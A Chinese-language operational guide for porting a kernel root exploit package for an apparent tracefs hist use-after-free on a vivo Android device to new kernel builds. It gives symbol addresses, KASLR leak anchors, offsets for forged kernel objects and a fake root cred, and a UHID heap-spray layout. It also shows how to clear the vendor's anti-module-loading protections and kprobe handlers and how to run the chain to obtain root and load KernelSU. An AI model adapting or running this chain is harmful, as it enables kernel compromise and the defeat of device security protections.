# 换内核 build 后的适配指南

本指南说明：当 `uname -r` 不再是
`6.12.81-android16-6-gc3e244f20fca-abogki576505657-4k` 时，怎样把本包重新标定到新内核。

当前所有硬编码地址、KASLR 锚点、BTF 偏移只对上面这个 build 成立。**build 一变，旧的
`railgun` 不能直接运行**；同 build 重启后只需重跑本包（见 `README.md`），不需要按本文修改。

本机 bootloader 锁定，不能刷第三方内核；本文只做**离线符号推导、重编译和 `/data` 下文件替换**，
不写 boot、system、vendor 或 vbmeta。官方 OTA 换内核会重启、使当前临时 root 消失，这是正常现象。
同设备、同一代 6.12.x、同一 KMI（当前为 `android16-6.12`）的自用设备安全研究场景可参考本文；
换到别的设备或 KMI 变化，需要重新评估整条链。

---

## 0. 先判断：换了 build 之后，什么时候能继续

| 情况 | 是否要重做适配 | 处理 |
|---|---|---|
| `uname -r` 完全相同，内核对应当前 build | 否 | 重启后重跑 `check_uhid.sh`、`run.sh` |
| `uname -r` 变了，仍是同设备 6.12.x / 同 KMI | 是 | 按本文第 1–6 节重新标定、重编、真机验证 |
| kernel 主版本或 KMI 变了 | 要换整套加载器，不是只改偏移 | 先找对应 KMI 的 SukiSU Nova/ksud；旧的 `KMI=android16-6.12` 不能硬套 |
| 新内核已合入 CVE-2026-99235 修复，或 `field_var_hist` 布局变了 | 停止 | 这条 tracefs hist 链不存在，不能靠改地址继续 |
| 关键 config 变了（尤其是 `CONFIG_MODULE_SIG_FORCE=y`、`CONFIG_RANDOM_KMALLOC_CACHES=y`、缺 UHID/TRACING/KPROBES） | 先停，重新评估 | 可能没有可用喷射、无法挂 kprobe 或无法加载模块 |
| 新固件更新了 `vr` / `hooks_defend` 模块 | 是 | 除了内核符号，还要重新核对厂商防护门和 `PHLE_DATA_OFF` |

换 build 后的处理顺序是：

```text
新内核文件 → 检查漏洞/config → 更新 profile → 重算 KASLR 锚点
→ 重抽 BTF 偏移 → 重算 vivo 门 → 换/确认 KMI 与 ksud
→ 重编译 → check_uhid.sh 的 SLIDE 通过 → run.sh / 真机日志
```

---

## 1. 需要使用哪些文件

### 1.1 新内核侧：必需文件

最方便的是拿到和该 build 对应的 `bootimg-package`（与本次附件 `bootimg-package.tar.gz`
结构相同）。至少要有下列文件：

| 文件 | 用途 | 从哪里来 |
|---|---|---|
| `boot.img` | 新 build 的原始 boot 镜像，是离线解析的起点 | 新固件/OTA 包、厂商刷机包或本机 boot 备份 |
| `Image` | boot.img 中的 ARM64 内核镜像；用于 BTF、IKCONFIG 和反汇编（如没有 vmlinux） | 从 boot.img 的 kernel 区段拆出；原包的 `parse_boot.py` 可解析 boot 头 |
| `vmlinux`（未 strip、带 `.symtab`） | 生成符号表、反汇编 KASLR 函数和门函数 | 匹配 build 的固件/内核 ELF；没有它就得从 Image 内嵌 kallsyms 重建，工作量和不确定性更大 |
| `System.map` | 查 7 个 profile 符号、vivo 门符号、KASLR 锚点，并给 `ksud_bind` 生成 kallsyms | 用 `nm -n vmlinux > System.map` 生成，或固件包直接提供 |
| `btf.bin` / BTF | 读结构体偏移、核对 `field_var_hist` 和 `hist_trigger_data` 大小 | 从 `Image` 的 BTF 段抽取（magic `0xeb9f`）；或用 `vmlinux` 的 `.BTF` |
| `kconfig.txt` | 检查漏洞/喷射/late-load 依赖的内核配置 | 从 `Image` 内嵌 IKCONFIG 解压，或匹配 build 的 config |

### 1.2 可选参考文件（本次适配没有提供）

| 文件 | 何时需要 | 本次情况 |
|---|---|---|
| `hooks_defend.ko`、`vr.ko` | 新固件更新了这两个厂商模块，要重新核对 PHLE 偏移或 vr/notifier/kprobe 门时 | **本次没有提供这两个 `.ko`**。当前 `PHLE_DATA_OFF=0x308` 和 `module_notify_list+0x40` 是参考同机型 99490 PD2505 适配资料、再用本机日志验证的 |
| SukiSU Nova APK / 其他 KMI 的 `kernelsu.ko` | KMI 变化或当前 `ksud` 不可用时 | 已安装 SukiSU Nova v3.0.0-r1；`ksud` 不再随包附带，运行时从已安装管理器的 `lib/arm64/` 取最大的 `.so`，其内嵌模块 KMI 为 `android16-6.12` |
| 99490 PD2505 适配资料（`mlc727/CVE-2026-99490`） | 重新核对 vivo 防护门时参考 | 本次参考过，包内没有附带 |

说明：`vr.ko`、`hooks_defend` 是设备运行时模块；本次只从 `/proc/modules` 确认它们存在，
并没有拿到它们的 `.ko` 文件。当前适配不是从这两个模块文件离线推导出来的；如果新固件更新了
它们，才需要尽量补充模块文件、厂商源码或同 build 的 99490 适配资料。

工具：

- `nm`、`objdump`（或 NDK/LLVM 的 `llvm-objdump`、`llvm-nm`）：生成 `System.map`、看图找 KASLR 锚点；
- 原 `bootimg-package` 的 `tools/parse_boot.py`、`tools/btf_dump.py`：解析 boot.img、从 `Image` 找 BTF；
- `bpftool` / `pahole`（可选）：打印 `btf.bin` 中的结构体；原包的 `btf_dump.py` 也可以。
  注意原 `btf_dump.py` 读取的是当前目录的 `Image`，在 `bootimg-package` 目录里运行它。

> 不要拿当前 `out/System.map`、`out/profile-6.12.81.txt` 去套新 kernel。没有匹配 build 的
> `System.map`/BTF 时，无法可靠重标定；不要盲试旧偏移。

### 1.3 本包内：需要修改或替换的文件

| 文件 | 改动 |
|---|---|
| `source/profile.rs` | 改 `RELEASE_TARGET` 和 `Profile::target()` 中的 7 个链接期符号地址 |
| `source/main.rs` | 改 KASLR 锚点、链接基址、vivo 门常量、BTF 结构偏移和 kprobe 常量（见第 3–5 节） |
| `System.map` | **必须换成新 build 的**；`ksud_bind` 和所有符号查询都依赖它 |
| `profile-<new-release>.txt` | 新建一份记录；可作为 `CVE99235_PROFILE` 的外部 profile（见 3.2） |
| `railgun` | 用新常量重新编译后的二进制（原 `cve99235`，Cargo 的 bin 名已改为 `railgun`） |
| `run.sh` / `chain.sh` | 默认不用改；KMI 变了改 `KMI=`，管理器包名变了改 `MGR=` |
| `check_uhid.sh` | 不用改；它只做环境/泄漏检查 |
| `ksud_bind.c` / `ksud_bind` | 一般不用改；它只做 `System.map + slide` 合成 kallsyms 和 mount namespace |
| `README.md` | 更新目标 build、真机结果和文件说明 |

`profile-6.12.81.txt` 是**记录/模板**，`run.sh` 默认不读它；不设置
`CVE99235_PROFILE` 时，`railgun` 使用编译进 `source/profile.rs` 的 `Profile::target()`。
外部 profile 文件只提供 `release` 和 7 个符号地址，**不能**替代 KASLR 锚点、门地址和 BTF 偏移的代码修改。

---

## 2. 检查新内核是否还能走这条链

### 2.1 漏洞是否存在

先用 BTF 看两个结构：

```sh
python3 tools/btf_dump.py field_var_hist hist_trigger_data
```

当前 build 的期望结果：

```text
== struct field_var_hist size 0x10
  hist_data                    byte=0x0
  cmd                          byte=0x8

== struct hist_trigger_data size 0x7e8
  ...
  event_file                   byte=0xe0
  ...
```

- `field_var_hist` 仍应为 `{hist_data, cmd}`；6.12.115 的修复把它改为 `{file, cmd}`（或等价格局）。
  如果新 kernel 是 6.12.115 及之后、或者厂商回移了该修复，**停止**，这条 UAF 链不存在。
- BTF 布局只是第一道检查。若你能拿到匹配 build 的 `trace_events_hist.c`，还要确认
  `unregister_field_var_hists()` / `del_hist_triggers()` 的释放和悬空引用路径没有被改掉。
- 记录 `hist_trigger_data` 的实际大小。当前是 `0x7e8`（2024 字节），所以 `kzalloc` 落在普通
  `kmalloc-2k`；本包用 1600 字节的 UHID report descriptor 去重占同一个 cache。若大小变到另一个
  kmalloc cache，UHID 1600 字节喷射不再命中，需要重新设计喷射（不要只改地址）。

### 2.2 核对 kconfig

`kconfig.txt` 至少确认下面是当前链依赖的值（这是当前 build 的基线，不是所有 kernel 的通用要求）：

```text
CONFIG_MODULES=y
CONFIG_MODVERSIONS=y
# CONFIG_MODULE_SIG_FORCE is not set
CONFIG_KALLSYMS=y
CONFIG_KALLSYMS_ALL=y
CONFIG_RANDOMIZE_BASE=y
CONFIG_ARM64_4K_PAGES=y
CONFIG_ARM64_VA_BITS_39=y
CONFIG_UHID=y
CONFIG_TRACING=y
CONFIG_FTRACE=y
CONFIG_HIST_TRIGGERS=y
CONFIG_KPROBES=y
CONFIG_KPROBE_EVENTS=y
CONFIG_SECURITY_SELINUX=y
CONFIG_MEMCG=y
CONFIG_SLAB_BUCKETS=y
# CONFIG_RANDOM_KMALLOC_CACHES is not set
CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y
CONFIG_CFI_CLANG=y
```

重点：

- `CONFIG_MODULE_SIG_FORCE=y`：late-load 会被强制签名拦截，本方案不再适用；
- `CONFIG_RANDOM_KMALLOC_CACHES=y`：kmalloc cache 随机化会削弱 UHID 与 hist 的复用，需先验证；
- 缺 `CONFIG_UHID` / `CONFIG_HIST_TRIGGERS` / `CONFIG_KPROBES` / `CONFIG_KPROBE_EVENTS`：
  对应的喷射、tracefs 链或 PHLE 泄漏不可用；
- `CONFIG_CFI_CLANG` 或厂商 CFI 方案变化时，重新确认伪造的 `trace_event_call` 调用
  `trace_event_reg` 仍能通过 CFI 检查。

### 2.3 KMI 与模块

`chain.sh` 默认执行：

```sh
ksud_bind ... ksud late-load --allow-shell --kmi android16-6.12 --package-name com.sukisu.nova
```

当前 `ksud` 运行时从已安装管理器获取（如 SukiSU Nova v3.0.0-r1），其内嵌模块的 vermagic
是 `6.12.76-4k`，KMI 为 `android16-6.12`。新 kernel 如果仍是同一 KMI，该 `ksud` 通常可以
继续用；若 KMI 或模块签名/保护策略变了，必须换用支持新 KMI 的 SukiSU Nova/ksud 及其内嵌 LKM，并修改
`run.sh`、`chain.sh` 里的 `KMI`（必要时改 `MGR`）。不要用强制加载去绕过 KMI 不匹配。

新内核上先确认：

```sh
uname -r
getprop ro.build.fingerprint
grep -E 'hooks_defend|vr ' /proc/modules
cat /proc/sys/kernel/kptr_restrict
ls -l /dev/uhid
```

---

## 3. 符号、profile 和 KASLR 锚点

### 3.1 从新 `vmlinux` / `System.map` 取符号

有未 strip 的 `vmlinux` 时：

```sh
nm -n vmlinux > System.map
```

然后确认这些符号并记录链接期地址：

```sh
grep -E ' (_text|_etext|trace_event_reg|global_trace|named_triggers|trigger_hist_cmd|init_task|ok_to_free_tracepoints|selinux_state|__tracepoint_sys_exit|module_notify_list|load_module|kprobe_table|module_sect_read|__traceiter_rss_stat|mm_trace_rss_stat|trace_event_raw_event_rss_stat)$' System.map
```

当前 build 的值（仅作对照）：

```text
_text                        0xffffffc080000000
trace_event_reg              0xffffffc0805ecf9c
global_trace                 0xffffffc082714790
named_triggers               0xffffffc0827168d8
trigger_hist_cmd             0xffffffc082716df0
init_task                    0xffffffc08266c100
ok_to_free_tracepoints       0xffffffc0828e699c
selinux_state                0xffffffc08290d6c8
__tracepoint_sys_exit        0xffffffc08281c880
module_notify_list           0xffffffc082707fd8
load_module                  0xffffffc08057c4e4
kprobe_table                 0xffffffc0828e6728
module_sect_read             0xffffffc0805827cc
__traceiter_rss_stat         0xffffffc08024abf8
mm_trace_rss_stat            0xffffffc0800ae884
trace_event_raw_event_rss_stat 0xffffffc0806e0328
```

- `_text` 同时是 KASLR slide 的基准。当前链接基址是 `0xffffffc080000000`；
  新 build 若页大小/VA_BITS/链接布局变了，`_text` 可能不同，必须更新 `main.rs` 的
  `TEXT_LINK`、`TEXT_LO`、`TEXT_HI`。
- 如果只有 `Image` 没有 `vmlinux`/`System.map`，必须先用匹配工具从内嵌 kallsyms 重建符号表；
  不能拿别的 build 的符号表替代。
- `System.map` 最终要放到测试目录，`chain.sh` 会把它交给 `ksud_bind` 生成运行时 kallsyms。

### 3.2 更新 profile

在 `source/profile.rs` 改：

```rust
pub const RELEASE_TARGET: &str = "<新的 uname -r>";

pub fn target() -> Self {
    Self {
        release: RELEASE_TARGET.to_string(),
        trace_event_reg: 0x...,
        global_trace: 0x...,
        named_triggers: 0x...,
        trigger_hist_cmd: 0x...,
        init_task: 0x...,
        ok_to_free_tracepoints: 0x...,
        selinux_state: 0x...,
    }
}
```

再新建 `profile-<new-release>.txt` 作为记录/外部 profile：

```text
release=<uname -r 的完整字符串>
token=<本次 kernel token，可省，仅记录>
trace_event_reg=0x...
global_trace=0x...
named_triggers=0x...
trigger_hist_cmd=0x...
init_task=0x...
ok_to_free_tracepoints=0x...
selinux_state=0x...
```

`release` 必须与运行中的 `uname -r` 完全一致，否则引擎在写内核之前就会拒绝。

- 默认不设置 `CVE99235_PROFILE` 时，使用 `Profile::target()`；所以最稳的是改 `profile.rs` 后重编译。
- 也可以用 `CVE99235_PROFILE=/path/to/profile.txt` 让引擎读取外部文件的 7 个地址；它仍然只覆盖
  这 7 个符号，KASLR 锚点、门地址、BTF 偏移不会变。改完 profile 还要继续改后面的内容。
- `check_uhid.sh`/`run.sh` 会继承当前环境；要临时使用外部 profile，可以 `export CVE99235_PROFILE=...`
  后再跑，但不要用 `CVE99235_IGNORE_RELEASE=1` 来绕过 release 检查。

### 3.3 重算 KASLR 锚点

当前 `source/main.rs` 顶部：

```rust
const RET_ITER: u64 = 0xffffffc0_8024ac4c;
const RET_MM:   u64 = 0xffffffc0_800ae8e8;
const RAW_EVENT_START: u64 = 0xffffffc0_806e0328;
```

它们来自当前 build 的反汇编：

- `RET_ITER` = `__traceiter_rss_stat` 里的 `blr x8` 的**返回地址**：
  当前 `__traceiter_rss_stat+0x50` 是 `blr x8`，所以取 `+0x54`。
- `RET_MM` = `mm_trace_rss_stat` 里的 `bl __traceiter_rss_stat` 的**返回地址**：
  当前 `+0x60` 是 `bl`，所以取 `+0x64`。
- `RAW_EVENT_START` = `trace_event_raw_event_rss_stat` 的函数起始地址。

用新 `vmlinux` 反汇编重新取这些位置：

```sh
objdump -d --start-address=<函数起始> --stop-address=<函数起始+0x100> vmlinux
# 或
llvm-objdump -d --start-address=<函数起始> --stop-address=<函数起始+0x100> vmlinux
```

检查 3 个函数的指令；函数内偏移变了就更新常量。`TEXT_LO` 取 `_text`，`TEXT_HI` 至少覆盖本次
内核代码/镜像的范围（当前是 `0xffffffc082500000`）；`TEXT_LINK` 取 `_text`。

KASLR 泄漏逻辑会用 `calls[i] - RET_ITER`/`calls[i] - RET_MM` 找 2MB 对齐的 slide，并用
`calls[0]` 是否落在 `[RAW_EVENT_START, RAW_EVENT_START+0x2000)`、以及是否至少 6 帧落在
`[TEXT_LO, TEXT_HI)` 做校验。锚点错时通常不会得到错误 slide，而是 `auto slide failed`；
**必须先用泄漏模式确认**后再跑完整链。

---

## 4. vivo 防护门与加载相关常量

当前 `source/main.rs`：

```rust
const SYS_EXIT_FUNCS_LINK: u64 = 0xffffffc0_8281c8c8;
const MODULE_NOTIFY_HEAD_LINK: u64 = 0xffffffc0_82708018;
const PHLE_DATA_OFF: u64 = 0x308;
const LOAD_MODULE_LINK: u64 = 0xffffffc0_8057c4e4;
const KPROBE_TABLE_LINK: u64 = 0xffffffc0_828e6728;
```

对应关系：

| 目标 | 当前推导 | 换 build 要做什么 |
|---|---|---|
| `SYS_EXIT_FUNCS_LINK` | `__tracepoint_sys_exit + 0x48` | 用新 `System.map` 找 `__tracepoint_sys_exit`；用 BTF 确认 `struct tracepoint.funcs` 偏移仍为 `0x48`（当前 struct tracepoint 大小 `0x50`，`funcs` 在 `0x48`） |
| `MODULE_NOTIFY_HEAD_LINK` | `module_notify_list + 0x40` | 找 `module_notify_list` 符号；用 BTF 确认 `struct blocking_notifier_head.head` 仍在 `0x40`（当前结构大小 `0x48`） |
| `LOAD_MODULE_LINK` | `load_module` | 新符号表直接查函数地址；若函数改名为别的模块加载入口，需要重新确认门位置 |
| `KPROBE_TABLE_LINK` | `kprobe_table` | 新符号表查表基址；确认 `struct kprobe` 偏移与 hash 规则未变 |
| `PHLE_DATA_OFF` | 当前 `hooks_defend` 的 `.data + 0x308` | **不能只看内核 BTF**；本次是从同机型 99490 PD2505 适配资料取得、用本机日志验证的（没有 `hooks_defend.ko` 文件）。若新固件更新了该模块，优先用匹配的 `.ko`/源码/新 99490 适配资料复核；写错地址有 panic 风险 |

补充核对：

- **PHLE 的 kprobe 泄漏**依赖 `module_sect_read`：探针用 `p:g99235h module_sect_read battr=$arg3:x64`
  取第三个参数，随后按 `module_sect_attr` 的偏移读 `.data` 地址。当前 BTF：
  `module_sect_attr.battr` 在 `0x0`、`module_sect_attr.address` 在 `0x48`；`bin_attribute.attr.name`
  仍在 `battr+0`。如果新内核改了 `module_sect_read` 的签名或 `module_sect_attr` 布局，
  要同步修改 `leak_hooks_defend_data()` 的取参/偏移，或回退到 `/sys/module/hooks_defend/sections/.data`
  （但实际设备上 `kptr_restrict=2` 时 sysfs 会返回 0）。
- **`load_module` kprobe 门**：引擎遍历 `kprobe_table`，比较 `kprobe.addr` 是否等于
  `load_module` / `load_module+8`，再清 `pre_handler`/`post_handler`。当前 BTF：
  `kprobe.addr=0x28`、`symbol_name=0x30`、`offset=0x38`、`pre_handler=0x40`、`post_handler=0x48`、
  `hlist` 在 `0x0`。当前 hash 计算使用
  `hash = addr * 0x61c8864680b583eb >> 58`（64 个 bucket）；换 build 后核对
  `KPROBE_HASH_BITS`/hash 规则是否仍相同，再改 `kprobe_bucket()`。
- `vr` / `hooks_defend` 若在新固件里改名、合并或新增门，不能假设旧门逻辑足够；要重读新模块的
  `module_init`/notifier/kprobe 注册和反模块加载逻辑，必要时更新写目标。

---

## 5. 要重抽的 BTF 偏移

以下偏移在 `source/main.rs` 中有的已是常量，有的直接写在 `build_payload()`/`verify_slot()`
里（注释标明“硬编码”）；**换 build 要全部核对**，只改显式常量不够。

### 5.1 task_struct / cred

| 结构体成员 | 当前偏移 | 用途 |
|---|---|---|
| `task_struct.real_cred` | `0x8f8` | 写假 cred 到 `real_cred` |
| `task_struct.cred` | `0x900` | 写假 cred 到 `cred` |
| `task_struct.tasks` | `0x638` | 遍历进程链表找本进程 task |
| `task_struct.pid` | `0x708` | 核对自己的 pid |
| `cred.usage` | `0x0` | 假 cred 的 usage=4 |
| `cred.uid` / `cred.euid` / `cred.fsuid` | `0x8` / `0x18` / `0x20` | 假 cred 零填充即为 uid 0 |
| `cred.cap_inheritable` | `0x30` | 写入 `CAPFULL` |
| `cred.cap_permitted` | `0x38` | 写入 `CAPFULL` |
| `cred.cap_effective` | `0x40` | 写入 `CAPFULL` |
| `cred.cap_bset` | `0x48` | 写入 `CAPFULL` |
| `cred.cap_ambient` | `0x50` | 写入 `CAPFULL` |
| `cred.security` | `0x80` | 从旧 cred 复制 |
| `cred.user` | `0x88` | 从旧 cred 复制 |
| `cred.user_ns` | `0x90` | 从旧 cred 复制 |
| `cred.ucounts` | `0x98` | 从旧 cred 复制 |
| `cred.group_info` | `0xa0` | 从旧 cred 复制 |

`CAPFULL` 当前为 `0x1ff_ffffffff`（适配 `cap_last_cap=40`）。新内核先看
`cat /proc/sys/kernel/cap_last_cap`；若上限增大，按 `(1 << (cap_last_cap + 1)) - 1` 更新。
`CRED_OFF=0x400` 是 payload 内部布局，不是内核偏移，但若 BTF 偏移改变导致假对象重叠，
要重新排布并验证。

### 5.2 tracefs 释放链 / 伪造对象

| 结构体成员 | 当前偏移 | 代码/用途 |
|---|---|---|
| `trace_event_file.event_call` | `0x10` | `TEF_CALL` |
| `trace_event_file.tr` | `0x28` | `TEF_TR` |
| `trace_event_file.triggers` | `0x38` | `TEF_TRIGGERS` |
| `trace_event_file.flags` | `0x48` | 假文件写 `0x41`（ENABLED|SOFT_DISABLED） |
| `trace_event_file.sm_ref` / `tm_ref` | `0x54` / `0x58` | 假文件各写 1 |
| `event_trigger_data.cmd_ops` | `0x18` | `EVD_CMDOPS` |
| `event_trigger_data.private_data` | `0x30` | `EVD_PRIV` |
| `event_trigger_data.list` | `0x40` | `EVD_LIST` |
| `event_trigger_data.name` | `0x50` | `EVD_NAME` |
| `event_trigger_data.named_list` | `0x58` | `EVD_NAMED` |
| `hist_trigger_data.event_file` | `0xe0` | `HTD_FILE` |
| `hist_trigger_data` 大小 | `0x7e8` | 决定 `kzalloc` 的 kmalloc cache 和 UHID 重占 |
| `trace_event_call.class` | `0x10` | `TEC_CLASS` |
| `trace_event_call` 的 tracepoint union | `0x18` | 假 call 指向假 tracepoint |
| `trace_event_call.flags` | `0x60` | 假 call 写 `0x10`（TRACEPOINT） |
| `trace_event_class.system` | `0x0` | `TCLASS_SYSTEM` |
| `trace_event_class.probe` | `0x8` | 假 class 的 probe |
| `trace_event_class.reg` | `0x18` | 指向真实 `trace_event_reg` |
| `trace_event_class.fields` | `0x30` | 假字段链表 |
| `tracepoint.name` | `0x0` | 假 tracepoint 名称 |
| `tracepoint.static_call_key` | `0x18` | 8 字节写目标（key） |
| `tracepoint.iterator` | `0x28` | 8 字节写入值（iterator） |
| `tracepoint.funcs` | `0x48` | 假 funcs 数组 |
| `tracepoint_func.func` / `data` / `prio` | `0x0` / `0x8` / `0x10` | 假回调数组 |
| `ftrace_event_field.link` | `0x0` | 字段链表 |
| `ftrace_event_field.name` / `type` | `0x10` / `0x18` | 假字段名/类型 |
| `ftrace_event_field.filter_type` | `0x20` | 假字段 |
| `ftrace_event_field.offset` | `0x24` | 假字段 offset=16 |
| `ftrace_event_field.size` | `0x28` | 假字段 size=4 |
| `ftrace_event_field.is_signed` | `0x2c` | 假字段 true |
| `ftrace_event_field.len` | `0x30` | 假字段 |

关键停止条件：`field_var_hist` 已不是 `{hist_data, cmd}`，或 `hist_trigger_data` 大小不再落
`kmalloc-2k`。此时先停止，不要仅仅修改上面的偏移后上真机。

### 5.3 厂商门 / kprobe 结构

| 结构体成员 | 当前偏移 | 用途 |
|---|---|---|
| `tracepoint.funcs` | `0x48` | `__tracepoint_sys_exit.funcs`；当前门地址=`符号+0x48` |
| `blocking_notifier_head.head` | `0x40` | `module_notify_list.head`；当前门地址=`符号+0x40` |
| `kprobe.hlist` | `0x0` | bucket 里下一个节点 |
| `kprobe.addr` | `0x28` | 匹配 `load_module`/`load_module+8` |
| `kprobe.symbol_name` | `0x30` | gatewalk 打印符号名 |
| `kprobe.offset` | `0x38` | gatewalk 打印 offset |
| `kprobe.pre_handler` | `0x40` | 清零 |
| `kprobe.post_handler` | `0x48` | 清零 |
| `module_sect_attr.battr` | `0x0` | kprobe 参数；名字在 `battr+0` |
| `module_sect_attr.address` | `0x48` | `.data` 地址 |

`PHLE_DATA_OFF=0x308` 不在内核 BTF 里；它是厂商 `hooks_defend` 模块内部的偏移，需随新固件
重新核对。

---

## 6. 重新编译、替换与测试

### 6.1 还原一个可编译的 crate

当前 `source/` 是扁平保存的源文件（完整 crate 目录已不在），重新编译前先搭出 Cargo 目录：

```sh
mkdir -p /root/workspace/railgun-new/src
cp /root/workspace/out/source/Cargo.toml /root/workspace/railgun-new/
cp /root/workspace/out/source/main.rs /root/workspace/out/source/profile.rs \
   /root/workspace/railgun-new/src/
cd /root/workspace/railgun-new
```

按第 3–5 节改 `src/profile.rs` 和 `src/main.rs`，然后静态编译：

```sh
export PATH=/root/.cargo/bin:$PATH
export RUSTUP_HOME=/root/.rustup CARGO_HOME=/root/.cargo
RUSTFLAGS='-C target-feature=+crt-static' \
  cargo build --release --target aarch64-unknown-linux-musl
```

产物是 `target/aarch64-unknown-linux-musl/release/railgun`。不要只改 `out/source/*.rs`
却不重编 `out/railgun`；两者必须来自同一份代码。

### 6.2 刷新包内文件

- 把新编译的 `railgun` 放到包的 `railgun`；
- 把新 build 的 `System.map` 放到包内（替换旧表）；
- 新建 `profile-<new-release>.txt`，把 7 个符号值和门/结构信息记入；
- 如 KMI/管理器变化，更新 `KMI=`、`MGR=`（`ksud` 会自动从已安装管理器获取）；
- 更新 `SHA256SUMS.txt`（至少覆盖 `railgun`、`ksud_bind`、`ksud_from_manager.sh`、`chain.sh`、`run.sh`、`check_uhid.sh`）；
- 建议先在独立目录（如 `out-new/`）保留旧包，成功后再替换手机上的包；不要覆盖仍处于
  `PARKING`（回收失败）的旧引擎所依赖的进程/文件。

### 6.3 真机测试顺序

1. **重启到干净状态**。换新内核后本来就会重启；旧 boot 上若曾跑过链，也应重启。
2. 把新包放到 `/data/local/tmp/ek99235-new/`（用独立目录避免旧 `run.log`/`DONE`/`slide` 干扰），
   例如：

   ```sh
   mkdir -p /data/local/tmp/ek99235-new
   cp /sdcard/Download/DSH-Go/ek99235-pd2505-new/* /data/local/tmp/ek99235-new/
   chmod 755 /data/local/tmp/ek99235-new/railgun \
              /data/local/tmp/ek99235-new/ksud_bind \
              /data/local/tmp/ek99235-new/*.sh
   ```

3. 以 shell（uid 2000）运行只读预检：

   ```sh
   D=/data/local/tmp/ek99235-new sh /data/local/tmp/ek99235-new/check_uhid.sh
   ```

   重点看：

   - `uname=$(...)` 与 profile 的 `release=` 完全一致；
   - `uid=2000`（不是 App 身份）；
   - `/dev/uhid` 存在、`tracefs` 可读、`per_cpu_raw` 可读；
   - `SLIDE=0x...` 有值，且是 2MB 对齐。

   如果 `SLIDE` 失败，先修 `RET_ITER`/`RET_MM`/`RAW_EVENT_START`/profile 地址；不要进入完整链。

4. 可选：只读查看 `load_module` 的 kprobe（不写内核内存）：

   ```sh
   env CVE99235_MODE=gatewalk /data/local/tmp/ek99235-new/railgun auto 400
   ```

   能看到 `load_module` 上的 `kpre`/`kppost` 或 bucket 42 的信息，说明门符号和 kprobe 表地址
   基本对齐；这和最终是否需要清 handler 仍以第三步后的日志为准。

5. 正式运行：

   ```sh
   D=/data/local/tmp/ek99235-new sh /data/local/tmp/ek99235-new/run.sh
   ```

   日志中应依次出现/确认：

   - `auto slide=0x...`；
   - `vr disarmed`；
   - `phle cleared`；
   - `nhle cleared`；
   - `kprobe gate: cleared N load_module handler(s)`；
   - `gate probe init_module(junk): rc=-1 errno=8`（ENOEXEC，门开）；
   - `kallsyms: N symbols`、`namespace ready` 和 `RESULT=OK`；
   - `kernelsu` 出现在 `/proc/modules`；
   - `RECLAIM=ok ...`（正常回收：恢复原 cred、关闭 UHID fd、进程退出）；
   - `ps` 中不再出现 `railgun`（如果出现，说明回收失败并仍停在 `PARKING`）；
   - `/system/bin/su -c id` 为 `uid=0 ... context=u:r:ksu:s0`，`getenforce` 为 `Enforcing`。

   正常回收失败时日志会留下 `reclaim: KSU su not ready` 或
   `reclaim: credential restore failed`，然后保持 `PARKING`。此时不要 kill；重启后再试。
   调试时设 `CVE99235_NO_RECLAIM=1` 可强制使用旧的 PARKING 行为。

6. 失败时看 `run.log`、`chain.log`、`DONE` 和失败表（`README.md` 的「失败与恢复」）：
   - `auto slide failed`：profile/KASLR 锚点没对齐；
   - `no UHID fd`：不是 shell 身份或 `/dev/uhid` 权限变化；
   - `slot not verified` / `round ... verify`：喷射没有收回 slot；该 boot 可能已被污染，重启后再试；
   - `Cannot parse kallsyms`：`System.map`/slide/`ksud_bind` 或 `ksud` 的 KMI 不匹配；
   - `init_module ... EPERM`：`load_module` kprobe 门或模块签名/厂商保护未按预期清除；
   - 设备重启/卡死：链的已知风险；重启后重新预检。

**只有在日志显示 `PARKING`（回收失败）时才需要保留；不要 `kill` 处于 `PARKING` 的
`railgun`；要清掉临时 root 就重启。** 也不要点击管理器里的
「安装 / boot-patch / 刷写」按钮来替代本文流程；本方案只走 `ksud late-load`，不改 boot。

---

## 7. 最后的停止条件

出现以下任一情况，应当停止并重新评估，而不是继续调地址：

- `field_var_hist` 已改成 `{file, cmd}` 或等价修复 → CVE-2026-99235 的 UAF 前提不存在；
- `hist_trigger_data` 不再落普通 kmalloc-2k，或 `CONFIG_RANDOM_KMALLOC_CACHES=y` 导致 UHID 无法复用；
- 缺 `UHID` / `TRACING` / `HIST_TRIGGERS` / `KPROBES` / `KPROBE_EVENTS`，或 UHID、tracefs 被 SELinux 拒绝；
- `CONFIG_MODULE_SIG_FORCE=y` 或厂商强制模块签名，清 kprobe 也无法 `init_module`；
- 新固件改了 `vr`/`hooks_defend` 的门逻辑，且没有匹配模块文件、源码或同 build 的 99490
  适配资料可确认 `PHLE_DATA_OFF` 和 notifier/kprobe 目标（不要靠猜）；
- KMI 或主版本变化，没有对应 KMI 的 `ksud`/内嵌 LKM；
- 拿不到匹配 build 的 `System.map`/BTF，或无法确认 `_text` 链接基址。

错误的偏移或门地址有可能导致 kernel panic/重启。测试前保留当前可用的旧包；出错后先重启到
干净状态，再按第 2 节重新核对。
